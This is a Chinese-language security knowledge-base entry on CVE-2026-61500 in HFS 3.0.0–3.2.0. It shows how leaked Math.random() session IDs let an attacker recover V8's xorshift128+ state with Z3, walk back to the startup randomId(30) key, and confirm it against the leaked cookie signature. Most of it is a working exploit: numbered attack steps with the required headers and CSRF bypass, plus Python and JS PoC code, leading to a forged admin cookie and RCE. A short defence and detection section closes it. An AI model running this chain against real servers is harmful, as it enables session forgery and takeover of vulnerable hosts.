---
id: crypto-prng-hfs-math-random-invstep-slide-session-key-recovery
title: V8 Math.random xorshift128+ 逆步进沿流滑窗恢复会话签名密钥：4 个泄露 sid 解出 128 位状态，回溯 randomId(30) 候选并用泄露的 keygrip HMAC-SHA1 签名离线自校验（HFS 3.0.0–3.2.0）
type: scenario
domain: crypto
path: crypto/prng
technique: v8-math-random-invstep-slide-session-key-recovery
tags:
- crypto
- prng
- v8
- xorshift128
- z3
- state-recovery
- key-recovery
- session
- hmac
- nodejs
cve:
- CVE-2026-61500
affected_versions: HFS 3.0.0–3.2.0（3.2.1 修复）
severity: critical
confidence: high
status: draft
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/crypto/prng/crypto-prng-hfs-math-random-invstep-slide-session-key-recovery/
draft: false
kb_aliases:
- V8 Math.random 滑窗恢复密钥
- xorshift128+ 逆步进 invStep
- randomId(30) 密钥回溯
- Math.random 会话签名密钥
- keygrip HMAC-SHA1 签名自校验
- sid 泄露恢复签名密钥
- CVE-2026-61500
---

## 一句话结论

Node.js 应用的会话签名密钥若来自 `Math.random()` 派生的 `randomId(30)`，而同一 PRNG 流又经只签名不加密的 koa-session cookie 泄露（`loginSrp1` 把 `sid = Math.random()` 写进 `ctx.session.loggingIn`），则 4 个连续 `sid` 即可在 Z3 中解出 xorshift128+ 的 128 位状态（0.012 s）；步进是双射，用 `invStep` 沿流前后滑窗覆盖进程启动阶段，枚举 `randomId(30)` 候选（3 次 `Math.random().toString(36).substring(2,12)` 拼接），再用泄露的 `hfs_http.sig`（keygrip HMAC-SHA1）对候选密钥做离线自校验，命中即得到会话签名密钥（HFS 3.0.0–3.2.0，CVE-2026-61500）。

## 原理

- **同一 PRNG 流**：HFS 3.0.0–3.2.0 的 Koa `app.keys`（会话 cookie 签名密钥）来自 `randomId(30)`，其底层是 `Math.random()`；未认证登录第一步 `loginSrp1` 又用 `sid = Math.random()` 生成握手标识并写入 `ctx.session.loggingIn`。V8 的 `Math.random()` 每个 isolate 共享一份全局状态，两处共用同一条 xorshift128+ 流。
- **泄露点（只签名不加密）**：koa-session 把整个 session 对象 `base64(JSON)` 后签名写入 cookie。未认证 POST `loginSrp1` 的 `Set-Cookie` 里 `hfs_http` 可直接 base64 解码，`loggingIn.sid` 就是 `Math.random()` 的完整 double（17 位有效数字，足以唯一还原），`hfs_http.sig` 是 keygrip 签名。
- **xorshift128+ 可解**：状态 128 位（两个 64 位字），步进只有异或/移位（GF(2) 线性）；V8 的 `NextDouble()` 先 `XorShift128` 再 `ToDouble(更新后的 state0)`（即调用前的 state1）。把 `(state0,state1)` 设为 BitVec 未知量、逐次展开并加约束 `LShR(state0, 64-BITS) == observed`，Z3 秒解。
- **缓存逆序**：`MathRandom` 内建函数从 `MATH_RANDOM_CACHE`（`FixedDoubleArray`，`RefillMathRandom` 一次生成 64 个）按索引 63→0 递减取值，即连续调用拿到的是**生成顺序的逆序**（先调用的反而后生成）。约束要反着加：`vals[n-1-k] == obs[k]`。实测 132 个连续输出，只有跨 64/128 边界的三元组 unsat，批次大小确为 64。
- **位宽是运行时属性**：`ToDouble` 源码写 `>>11 / 2^53`，但实测本机 tsx / Node 22.22.2（V8 12.4）为 52 位 `(state0>>12)/2^52`（`sid×2^53` 恒为偶数），Docker 官方打包镜像（Node 24 / V8 13.6）为 53 位 `(state0>>11)/2^53`。位宽猜错，Z3 永远 unsat。
- **精确还原**：`f = Fraction(float(sid)); raw = f.numerator*(1<<BITS)//f.denominator; assert raw/(1<<BITS) == float(sid)`。`struct` 位模式取的是 IEEE754 指数+尾数（错），`int(sid*2^BITS)` 只在 BITS 选对时精确。
- **步进可逆 → 双向滑窗**：xorshift128+ 步进是双射，`invStep` 由 (A,B) 还原 (a,b)：`b=A; C=B^b^(b>>26); t=C^(C>>17)^(C>>34)^(C>>51); a=(t^(t<<23)^(t<<46))&M64`。恢复状态后向前回退 WINDOW 步再展开 2×WINDOW 步，就覆盖了启动时生成密钥的流段（本机 tsx 200 步够用，Docker 镜像需 20000 步）——不需要知道密钥是第几次调用。
- **randomId(30)**：`len>10` 递归拆成 `randomId(10)+randomId(10)+randomId(10)`，恰好消耗 3 次 `Math.random()`；每段是 `Math.random().toString(36).substring(2,12).replace(/l/g,'L')`。`toString(36)` 是高位在前的常规进制表示，必须原样复刻（直接交给 node 算最稳，手写取模循环会得到完全不同的串）。
- **签名自校验（离线）**：keygrip 签名 = `HMAC-SHA1(key, "hfs_http=<base64session>")` → base64 → `+`→`-`、`/`→`_`、去 `=`。泄露的 `hfs_http.sig` 就是 oracle：对滑窗里每个候选三元组算出密钥后重算 HMAC 比对，唯一命中即服务端密钥（文章：398 个候选，第 205 个命中），全程离线，不需要再发包。
- **「启动时随机」不增加安全性**：状态可逆，密钥与 sid 只是同一条流上「第几步」的差别。

## 触发条件

- 目标为 HFS 3.0.0–3.2.0（3.2.1 修复：`sid=randomUUID()`、密钥改 `randomBytes(32)`）。
- 未显式设置 `COOKIE_SIGN_KEYS`（否则密钥来自环境变量，不在 PRNG 流上）。
- 存在有效账号：`loginSrp1` 对不存在账号先返回 401，不调用 `Math.random()`。
- 能连续发多次 `loginSrp1`（4 次），且这几次观测之间没有其它 `Math.random()` 消耗、并落在同一个 64 值缓存批次内（命中概率约 61/64，低峰期连发即可）；观测按 `_expire` 排序才是真实调用顺序。
- POST 需带 `x-hfs-anti-csrf: 1` 头，否则 `418 I'm a Teapot`（CSRF 检查只防浏览器跨站，脚本加头即过）。
- 先实测确定 BITS（52 还是 53）。

## 利用步骤

1. 未认证 `POST /~/api/loginSrp1`，body `{"username":"admin"}`，头 `x-hfs-anti-csrf: 1` → 200，`Set-Cookie` 含 `hfs_http`（base64 JSON）与 `hfs_http.sig`。
2. base64 解码 `hfs_http` → `loggingIn.sid` 即 `Math.random()` double；连发 4 次，按 `_expire` 排序得 `obs[0..3]`。
3. 定 BITS：`Fraction(sid)*2^53` / `*2^52` 的分母特征（或模型判定：枚举 use_sum/after/bits/reverse 组合，仅 sum=False、after=True、reverse=True 为 sat）。
4. 用 `Fraction` 精确还原 4 个整数。
5. Z3 建模（n=4，逆序加约束）解出 `(state0, state1)`。
6. `invStep` 回退 WINDOW 步，再 `step` 2×WINDOW 步收集 `state0>>(64-BITS)` 得窗口序列。
7. 对每个相邻三元组用 node 算 `randomId(30)` 候选：`f(v1)+f(v2)+f(v3)`，`f = v => v.toString(36).substring(2,12).replace(/l/g,'L')`。
8. 用泄露的 `hfs_http.sig` 对候选做 HMAC-SHA1 比对，命中即签名密钥。
9. 用该密钥伪造管理员 cookie 并 RCE（见 [[web-generic-auth-cookie-hfs-koa-session-keygrip-cookie-forge-server-code-rce]]）。

## PoC

```python
from fractions import Fraction
from z3 import BitVec, BitVecVal, LShR, Solver, sat

BITS = 52   # 本机 tsx / Node 22 为 52（state0>>12）；Docker 官方打包版实测 53（state0>>11）

def to_int(x):
    f = Fraction(float(x))
    return f.numerator * (1 << BITS) // f.denominator

def z3_step(a, b):
    x = a ^ (a << 23)
    x = x ^ LShR(x, 17)
    x = x ^ b
    x = x ^ LShR(b, 26)
    return b, x

def recover(obs):                     # obs 按调用顺序
    n = len(obs)
    s0, s1 = BitVec('s0', 64), BitVec('s1', 64)
    sol = Solver(); a, b = s0, s1; vals = []
    for _ in range(n):
        a, b = z3_step(a, b)
        vals.append(LShR(a, 64 - BITS))          # 步进后的 state0 高位
    for k in range(n):
        sol.add(vals[n - 1 - k] == BitVecVal(to_int(obs[k]), 64))   # 缓存逆序
    assert sol.check() == sat
    m = sol.model()
    return m[s0].as_long(), m[s1].as_long()

M64 = (1 << 64) - 1
def inv_step(A, B):                   # 还原步进前的 (a,b)
    b = A
    C = B ^ b ^ (b >> 26)
    t = C ^ (C >> 17) ^ (C >> 34) ^ (C >> 51)
    a = (t ^ (t << 23) ^ (t << 46)) & M64
    return a, b
```

```js
// randomId(30) = 三次 randomId(10)：v 为窗口里的 52/53 位整数
const f = v => v.toString(36).substring(2, 12).replace(/l/g, 'L');
const key = f(v1) + f(v2) + f(v3);
```

```python
import base64, hashlib, hmac
def sign(data, key):
    s = hmac.new(key.encode(), data.encode(), hashlib.sha1).digest()
    return base64.b64encode(s).decode().replace('/', '_').replace('+', '-').replace('=', '')
# 命中条件：sign(f"hfs_http={leaked_b64}", key) == leaked_sig
```

实测样例（52 位环境，4 个连续 sid）：`0.5139371355728883, 0.9814776379931149, 0.02734309349890407, 0.283172930480881` → 恢复状态 `state0=0x0486c2940e28a249, state1=0x487e056b87223888`；窗口 398 个候选，第 205 个命中。

## 变体与关联

- 变体（模型判定）：用 node 自己产生的连续输出把候选模型逐个判一遍——输出取 state0 还是 s0+s1、步进前还是步进后、52 还是 53 位、缓存正序还是逆序；只有 `sum=False` + `reverse=True` 为 sat，`sum=True` 全部 unsat；52/53 都能 sat（53 更松），靠分母统计区分。
- 变体（其他 PRNG/运行时）：SpiderMonkey、JSC 的 Math.random 算法不同需换步进；MT19937、LCG 各有自己的状态恢复与逆向方法。
- 关联：[[crypto-prng-v8-math-random-xorshift128-state-recovery-z3]]（基础版：5 个输出预测下一个 double）、[[crypto-prng-math-random-sharekey-recovery]]（hook Math.random 还原小程序 shareKey）、[[web-generic-auth-cookie-hfs-koa-session-keygrip-cookie-forge-server-code-rce]]（拿到密钥后的 cookie 伪造 → server_code RCE）。
- 边界：观测必须在同一 64 值批次内连续；中间有别的 `Math.random()` 消耗（别人登录等）或跨批次则窗口被打断，需重新收集。显式设置 `COOKIE_SIGN_KEYS` 时不成立。

## 检测与防御

- 升级 3.2.1+（sid→randomUUID、密钥→randomBytes(32)）；升级后**轮换 `COOKIE_SIGN_KEYS` 并重启**（无状态 cookie 只换代码不换密钥，旧伪造 cookie 仍有效）；重置口令；检查 `server_code`、插件目录、`/root/.ssh/authorized_keys`、`/etc/ld.so.preload`。
- 代码审计：`grep -rn "Math\.random\|randomId\|randomString" src/`，找「输出可被外部观测」∩「用于生成密钥/token/会话 ID」的交集；密钥用 `crypto.randomBytes(32)` 或环境变量，公开标识用 `crypto.randomUUID()`。
- 检测：源码层 `api.auth.ts` 是否仍有 `Math.random`、`index.ts` 是否仍 `randomId(30)`；配置层 `server_code` 是否被设置；同一 IP 短时间多次 `loginSrp1`；伪造 session 只含 `username`/`allow_session_ip_change` 而无正常登录字段。
